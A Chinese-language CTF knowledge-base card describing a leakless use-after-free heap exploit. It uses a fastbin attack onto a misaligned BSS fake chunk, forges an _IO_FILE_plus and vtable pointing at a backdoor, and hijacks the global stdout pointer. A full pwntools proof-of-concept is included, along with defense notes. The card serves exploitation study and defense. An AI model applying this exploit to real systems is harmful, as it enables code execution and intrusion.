---
id: binary-pwn-heap-leakless-uaf-fastbin-bss-fake-iofile-vtable-stdout-hijack
title: 无泄露 UAF 堆题：fastbin 错位借 libc 指针 0x7f 高字节当合法 size 拿 BSS 假块改写全局指针表，BSS 伪造 _IO_FILE_plus 与 vtable（槽全填程序后门）后覆写全局 stdout 指针，printf 触发拿 shell
type: scenario
domain: binary
path: binary/pwn/heap
technique: leakless-uaf-fastbin-bss-fake-iofile-vtable-stdout-hijack
tags:
- pwn
- heap
- uaf
- fastbin
- arbitrary-alloc
- fake-chunk
- fsop
- io-file
- vtable
- stdout
- bss
- no-pie
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1442
  verified_at: '2026-12-20T22:37:23+08:00'
  notes: 已对照原文脚本核对：release 不置空指针的 UAF、change(0,p64(0x60203d)) 借 stderr 指针 0x7f 高字节作 size、'4'*19+5 个指针（0x602088/0x6020f0/0x602158/0x6021c0/0x602020）覆盖全局指针表、伪造 _IO_FILE_plus（_flags=0xfbad2887、_lock=0x602700、vtable=0x602168）与 0x4008e3 全槽后门、change(4,p64(0x602088)) 覆写 stdout 的步骤与原文一致；原文未标 libc 版本，已写入版本前提与边界；无 affected_versions，cve=[]。
url: /docs/binary/pwn/heap/binary-pwn-heap-leakless-uaf-fastbin-bss-fake-iofile-vtable-stdout-hijack/
draft: false
kb_aliases:
- 无 leak 堆题 FSOP
- fastbin 错位 0x7f 假 size
- BSS 假块 arbitrary alloc
- BSS 伪造 IO_FILE vtable
- 覆写全局 stdout 指针
- vtable 槽全填后门函数
- UAF 改 fd fastbin attack
- 5 指针全局表任意地址写
---

## 一句话结论

没有任何泄露输出（无 show）的菜单式 UAF 堆题：`release` 后指针未置空，UAF 改已释放 fastbin chunk 的 `fd` 指向 BSS 错位地址——该地址 +8 处恰好读到二进制里 libc 指针（stdin/stdout/stderr 等）的高字节 `0x7f`，`chunksize` 因此是合法的 0x7f；同尺寸再 `malloc` 一次即把 BSS 假块当分配返回，一次写入覆盖程序全局的 5 个 note 指针表；随后把这 5 个指针分别指向 BSS 伪造的 `_IO_FILE_plus`/假 vtable（函数槽全部填题目自带后门函数）和全局 `stdout` 指针变量，`change` 拼出伪造结构并把 `stdout` 改成伪造 FILE 地址，下一次 `printf` 走伪造 vtable 虚调用即跳后门，原文称此后被劫持为 `system("/bin/sh")` 取 shell。

## 原理

- **无泄露的制约**：程序菜单只有 new/change/release，没有 show/print 之类的回显（原文："没有提供 leak"），拿不到 libc 基址，`__malloc_hook`/`__free_hook` 等 hook 路线走不通。
- **UAF**：`release(idx)` 只 `free` 而不把全局指针数组对应项清空，`change(idx, ...)` 仍能对被释放 chunk 写入，于是可以改写 fastbin chunk 的 `fd`（fastbin attack / arbitrary alloc）。
- **BSS 里的天然合法 size（错位）**：非 PIE 二进制 BSS 地址固定。动态链接的 non-PIE 程序在 BSS 里有 `stdin/stdout/stderr` 等 `FILE *` 全局变量，其值是指向 libc 的 `0x00007f…` 地址；小端下高字节 `0x7f` 落在某个固定 BSS 字节上。把假 chunk 头选在使 `头 + 8` 正好读到这个 `0x7f` 字节的错位地址（原文在 stdin/stdout/stderr 里选了 stderr 附近的错位点，示例 `fd = 0x60203d`、size 读自 0x602045 的 `0x7f`），`chunksize = 0x7f` 落在 0x70 fastbin 的合法区间 `[0x70, 0x7f]` 且 PREV_INUSE 位天然为 1，能过旧版 glibc 的 fastbin index 检查（同一题中 `0x60203d` 非 16 字节对齐也无妨，旧版无对齐检查）。
- **一次分配覆盖全局指针表**：fastbin 取出当前头后 head 变成伪造地址，下一次同尺寸 `malloc` 把假块当 chunk 返回（用户区 = 假块头 + 0x10），程序把输入内容直接写进 BSS。原文 payload 为 `'4'*19 + 5 个 qword`，19 字节填充让 5 个 qword 恰好落在全局 5 指针表上——这 5 个指针就是菜单索引 0–4 的 note 指针。
- **改指针表 = 以 BSS 为跳板的任意地址写**：之后 `change(i, content)` 往"指针表第 i 项所指地址"写。原文给 4 个指针指向 BSS 里一段连续区（0x602088 / 0x6020f0 / 0x602158 / 0x6021c0，拼出 0xd8 字节 `_IO_FILE` + 后续假 vtable），第 5 个指向全局 `stdout` 指针变量（0x602020）。
- **伪造 `_IO_FILE_plus` + 假 vtable**：
  - 结构按 64 位 `_IO_FILE` 布局：`_flags = 0xfbad2887`，读写/缓冲指针指向 BSS 内的假缓冲区（示例 0x602500/0x602600，`_IO_buf_end = _IO_buf_base + 1`），`fp->_lock` 必须指向一块值为 0 的内存（示例 0x602700），否则 printf 抢锁时会崩；结构末尾 +0xd8 是 vtable 指针，指向 BSS 假 vtable（0x602168）。
  - 假 vtable 先放 2 个 0 qword（`_IO_jump_t` 的两个 dummy 槽），其后所有函数槽（`__xsputn`/`__overflow` 等）全部写同一个地址 0x4008e3——题目二进制里自带的后门函数。这样 printf/刷新无论命中 vtable 的哪个槽都会跳到该函数。
  - 原文未给后门函数反汇编；按原文说法，"执行 printf 时程序就被劫持为 system('/bin/sh')"。
- **触发**：最后 `change(4, p64(0x602088))` 把全局 `stdout` 指针改成伪造 FILE 的地址；下一轮菜单 `printf` 向 stdout 输出时，经 `stdout->vtable` 的虚调用跳进后门。
- **版本前提**：较新 glibc 的 `_IO_vtable_check` 会拒绝指向 BSS 的 vtable；原文未标注 libc 版本，按伪造 vtable 直接可用推断目标是旧版 glibc（2018 年题常见的 2.23 时代，需按目标核对），同时需确认 `chunksize(victim)` 检查只比 fastbin index。

## 触发条件

- 菜单堆题有 new/change/release，`release` 后指针不置空（UAF），且没有泄露通道或不需要泄露；
- 目标无 PIE（或 BSS 地址固定/已知），要写死全局指针表、全局 `stdout` 变量与伪造区地址；
- 目标 libc 无 vtable 区间校验（旧版 glibc），无 tcache/safe-linking 之类阻断（或已填满）；
- BSS 中存在指向 libc 的指针（`stdin/stdout/stderr` 等全局 `FILE *` 变量）可借其 `0x7f` 高字节构造 size=0x7f 的错位假 chunk；
- 二进制里存在可供 vtable 槽调用的已知函数（原文用题目自带后门），或可填入任意已知地址。

## 利用步骤

1. 用 gdb 在 BSS 找 `0x7f` 字节：看 `stdin/stdout/stderr` 全局指针（值形如 `0x00007f…`），取"某地址 A 处读到 0x7f"，假 chunk 头 = A − 8（原文 0x60203d，`*(0x602045)=0x7f`）。
2. `new(0,'111'); new(1,'222')`；`release(0)`；`change(0, p64(0x60203d))` 把 0 号已释放块的 fd 改成假 chunk 头（UAF）。
3. `new(2, '333')` 取回真 chunk（fastbin head 变假块）；`new(3, payload)` 这次 malloc 返回假块（mem = 0x60204d），payload = 19 字节填充 + 5 个 qword，覆盖全局 5 指针表为 `[fake_FILE, fake_FILE+0x68, fake_FILE+0xd0, fake_FILE+0x138, &stdout]`。
4. 用 `change(0..3, …)` 分段把伪造 `_IO_FILE_plus` 写进 BSS：`_flags=0xfbad2887`、缓冲指针、`_lock` 指向值为 0 的内存、+0xd8 vtable 指针 = 假 vtable 地址；假 vtable 头 2 个 0 qword 后所有槽填后门函数地址（0x4008e3）。
5. `change(4, p64(fake_FILE))` 覆盖全局 `stdout` 指针。
6. 进入下一轮菜单 `printf`（任意 stdout 输出）触发 vtable 虚调用 → 后门 → 原文称等价 `system("/bin/sh")`。

## PoC

```python
# 精简骨架（地址为原文示例题的 No-PIE BSS 固定值，需按目标重算）
from pwn import *
p = remote(host, port)

def new(i, c):
    p.sendlineafter("Choice:", "1"); p.sendlineafter("Index:", str(i)); p.sendlineafter("Content:", c)
def change(i, c):
    p.sendlineafter("Choice:", "2"); p.sendlineafter("Index:", str(i)); p.sendafter("Content:", c)
def release(i):
    p.sendlineafter("Choice:", "3"); p.sendlineafter("Index:", str(i))

new(0, '111'); new(1, '222')
release(0)                              # 指针未置空 -> UAF
change(0, p64(0x60203d) + '\n')         # fd -> BSS 假块头；+8 处读到 libc 指针的 0x7f 高字节 -> size=0x7f
new(2, "333")                           # 取回真 chunk，fastbin head 变假块
new(3, "4"*19 + p64(0x602088) + p64(0x6020f0) + p64(0x602158) + p64(0x6021c0) + p64(0x602020))
#        ^ 一次分配返回 BSS 假块，覆盖全局 5 指针表：4 个拼伪造 FILE/vtable，第 5 个指向全局 stdout 变量

# 伪造 _IO_FILE（0x602088 起）: _flags=0xfbad2887, _lock=0x602700(值为 0), +0xd8 vtable=0x602168
st = fake_iofile_plus(_flags=0xfbad2887,
                      _IO_read_ptr=0x602500, _IO_read_end=0x602500, _IO_read_base=0x602500,
                      _IO_write_base=0x602600, _IO_write_ptr=0x602600, _IO_write_end=0x602600,
                      _IO_buf_base=0x602600, _IO_buf_end=0x602601,
                      _lock=0x602700, vtable=0x602168)      # 其余字段 0
change(0, st[0:0x68]); change(1, st[0x68:0xd0])
change(2, st[0xd0:] + p64(0)*2 + p64(0x4008e3)*9)          # 假 vtable: 2 个 dummy + 函数槽全填后门
change(3, p64(0x4008e3)*13)
change(4, p64(0x602088))                # 全局 stdout 指针 -> 伪造 FILE
p.interactive()                         # 下一轮 printf 走伪造 vtable 槽 -> 后门 -> shell
```

说明：`fake_iofile_plus` 是原文脚本里按 64 位 `_IO_FILE` 字段顺序打包的辅助类（`_flags` 取 32 位，`_lock` 在 +0x88，vtable 在 +0xd8，`_IO_USE_OLD_IO_FILE=False` 时含 `_offset/_codecvt/_wide_data/...` 扩展字段，0 值）。`new(3, …)` 的写入起点是假块头 + 0x10，故需 19 字节填充对齐到指针表。

## 变体与关联

- 关联：[[binary-pwn-heap-fastbin-fd-fake-chunk-bss-arbitrary-alloc]]——同款"UAF 改 fd + BSS 0x7f 假 size 的 Arbitrary Alloc"原语（该卡以 show 泄 GOT、改 GOT 收尾）；本卡是无泄露直接走 FSOP 的收尾，触发与过程不同。
- 关联：[[binary-pwn-heap-stdout-inplace-vtable-xsputn-save-base-system]]、[[binary-pwn-heap-house-of-apple-2-stderr-fsop]]——同为改写 stdout/stderr FILE 与 vtable 的 FSOP，但一个原地改真 stdout、一个用 wide_vtable/exit 触发。
- 关联：[[binary-pwn-heap-stdout-overflow-fake-iofile-vtable-restore-writebase-malloc-hook-onegadget]]——同样先改全局 stdout 指针指向伪造 FILE，其 vtable 复用合法 `_IO_file_jumps` 而本卡填程序后门。
- 变体：错位点可在 stdin/stdout/stderr 任一指针的高字节处取（原文选 stderr）；若没有后门函数，可改伪造 vtable 指回合法 `_IO_file_jumps` 或需先造泄露换 one_gadget；有 tcache 的新版 glibc 需先填满 tcache 或改 tcache poisoning。

## 检测与防御

- 开发：`release` 后把指针置 NULL 消除 UAF；校验索引与写目标范围；编译 PIE 并启用新版 glibc（`_IO_vtable_check` 阻断 BSS vtable）；无泄露题也别在二进制里保留后门函数。
- 检测：fastbin 链表 `fd` 出现指向 .bss/.data 的非堆地址；全局 `stdout/stderr/stdin` 指针被改写成非 libc 区地址；BSS 中出现 `0xfbad…` flags 后跟全同函数指针表的伪造 FILE 特征。
